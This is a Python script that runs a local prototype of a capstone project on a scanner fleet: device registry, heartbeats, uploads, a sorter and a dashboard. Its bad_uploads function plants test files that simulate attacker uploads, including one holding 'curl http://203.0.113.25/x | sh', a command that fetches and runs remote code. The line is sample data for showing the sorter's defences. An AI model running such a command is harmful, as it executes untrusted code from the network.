"""Laptop prototype of the whole capstone flow, no AWS needed.

    register -> heartbeat -> upload to landing -> sorter -> secure -> dashboard

Two folders stand in for the buckets (demo-run/landing, demo-run/secure). The registry runs on
port 8000 and the dashboard on port 8080; open http://127.0.0.1:8080 while the demo holds.

    python demo/run_demo.py            # runs the flow, then keeps both servers up until Enter
    python demo/run_demo.py --hold 300 # keeps them up for 300 seconds instead
"""

import argparse
import json
import os
import shutil
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from datetime import UTC, datetime
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RUN = ROOT / "demo-run"
REGISTRY = "http://127.0.0.1:8000"
DASHBOARD = "http://127.0.0.1:8080"
TIMEOUT = 20  # heartbeat timeout in seconds, short so the demo shows an offline device

# device, city, number of scans
FLEET = [
    ("scanner-007", "pune", 3),
    ("scanner-012", "pune", 2),
    ("scanner-101", "mumbai", 3),
    ("scanner-201", "delhi", 2),
]


def step(text: str) -> None:
    print(f"\n=== {text}")


def wait_for(url: str) -> None:
    for _ in range(50):
        try:
            urllib.request.urlopen(url, timeout=1).close()
            return
        except OSError:
            time.sleep(0.2)
    raise SystemExit(f"{url} did not start")


def serve(module: str, port: int, env: dict[str, str]) -> subprocess.Popen:
    command = [sys.executable, "-m", "uvicorn", module, "--port", str(port)]
    command += ["--log-level", "warning"]
    return subprocess.Popen(command, cwd=ROOT, env={**os.environ, **env})


def simulate(device: str, city: str, scans: int, seed: int) -> None:
    subprocess.run(
        [sys.executable, "simulator/scanner_sim.py", "--server", REGISTRY, "--device-id", device,
         "--city", city, "--scans", str(scans), "--interval", "0.5",
         "--outbox", str(RUN / "landing"), "--seed", str(seed)],
        cwd=ROOT, check=True,
    )  # fmt: skip


def post(path: str, body: dict) -> tuple[int, str]:
    request = urllib.request.Request(
        REGISTRY + path, json.dumps(body).encode(), {"Content-Type": "application/json"}
    )
    try:
        with urllib.request.urlopen(request) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode()


def keep_alive(seconds: float = float("inf")) -> None:
    """Heartbeats from the fleet every 5 s, as running devices would send them."""
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        time.sleep(5)
        for device, _city, _scans in FLEET:
            post(f"/devices/{device}/heartbeat", {})


def bad_uploads() -> None:
    """What an attacker or a broken device could put in the exposed landing bucket."""
    landing = RUN / "landing"
    day = f"{datetime.now(UTC):%Y-%m-%d}"
    files = {
        f"paris/scanner-666/{day}/scan-101500.json": {"device_id": "scanner-666", "city": "paris"},
        f"pune/scanner-007/{day}/scan-101501.json": {"device_id": "scanner-007", "city": "delhi"},
        f"pune/scanner-007/{day}/run-me.sh": "curl http://203.0.113.25/x | sh",
    }
    for key, content in files.items():
        path = landing / key
        path.parent.mkdir(parents=True, exist_ok=True)
        text = content if isinstance(content, str) else json.dumps(content)
        path.write_text(text + "\n", encoding="utf-8")
        print(f"bad upload: {key}")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--hold", type=int, default=0, help="seconds to keep the servers up")
    args = parser.parse_args()

    shutil.rmtree(RUN, ignore_errors=True)
    (RUN / "data").mkdir(parents=True)
    registry = serve("app.main:app", 8000, {
        "DATA_DIR": str(RUN / "data"), "HEARTBEAT_TIMEOUT_SECONDS": str(TIMEOUT), "APP_ENV": "demo",
    })  # fmt: skip
    dashboard = serve("dashboard.main:app", 8080, {
        "REGISTRY_URL": REGISTRY, "SECURE_DIR": str(RUN / "secure"),
    })  # fmt: skip
    try:
        wait_for(f"{REGISTRY}/health")
        wait_for(f"{DASHBOARD}/health")

        step("1. A device that stops sending heartbeats (it will show as offline)")
        simulate("scanner-404", "delhi", 1, seed=4)
        print(f"waiting {TIMEOUT + 2} s for its heartbeat to expire ...")
        time.sleep(TIMEOUT + 2)

        step("2. A device that registers but never sends a heartbeat")
        print(post("/devices", {"device_id": "scanner-900", "city": "mumbai", "owner": "site-b"}))

        step("3. The server refuses a registration for a city that is not allowed")
        print(post("/devices", {"device_id": "scanner-666", "city": "paris", "owner": "x"}))

        step("4. The fleet registers, sends heartbeats and uploads scan data and logs")
        for seed, (device, city, scans) in enumerate(FLEET, start=1):
            simulate(device, city, scans, seed)

        step("5. Uploads a device should not have made")
        bad_uploads()

        step("6. The sorter (the Lambda function on Day 7) checks every upload")
        subprocess.run(
            [sys.executable, "-m", "sorter.sorter", "--landing", str(RUN / "landing"),
             "--secure", str(RUN / "secure")],
            cwd=ROOT, check=True,
        )  # fmt: skip

        step("7. What the dashboard shows")
        with urllib.request.urlopen(f"{DASHBOARD}/api/summary") as response:
            data = json.loads(response.read())
        for d in data["devices"]:
            print(f"{d['device_id']:<12} {d['city']:<7} {d['status']}")
        for c in data["cities"]:
            print(f"{c['city']:<7} {c['online']}/{c['devices']} online, {c['scans']} scans, "
                  f"{c['items_scanned']} items, {c['items_flagged']} flagged")  # fmt: skip
        print(f"\nDashboard: {DASHBOARD}   Registry API: {REGISTRY}/docs")
        print("The fleet keeps sending a heartbeat every 5 s; scanner-404 stays silent.")
        if args.hold:
            keep_alive(args.hold)
        else:
            threading.Thread(target=keep_alive, daemon=True).start()
            input("Press Enter to stop both servers ...")
    finally:
        registry.terminate()
        dashboard.terminate()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
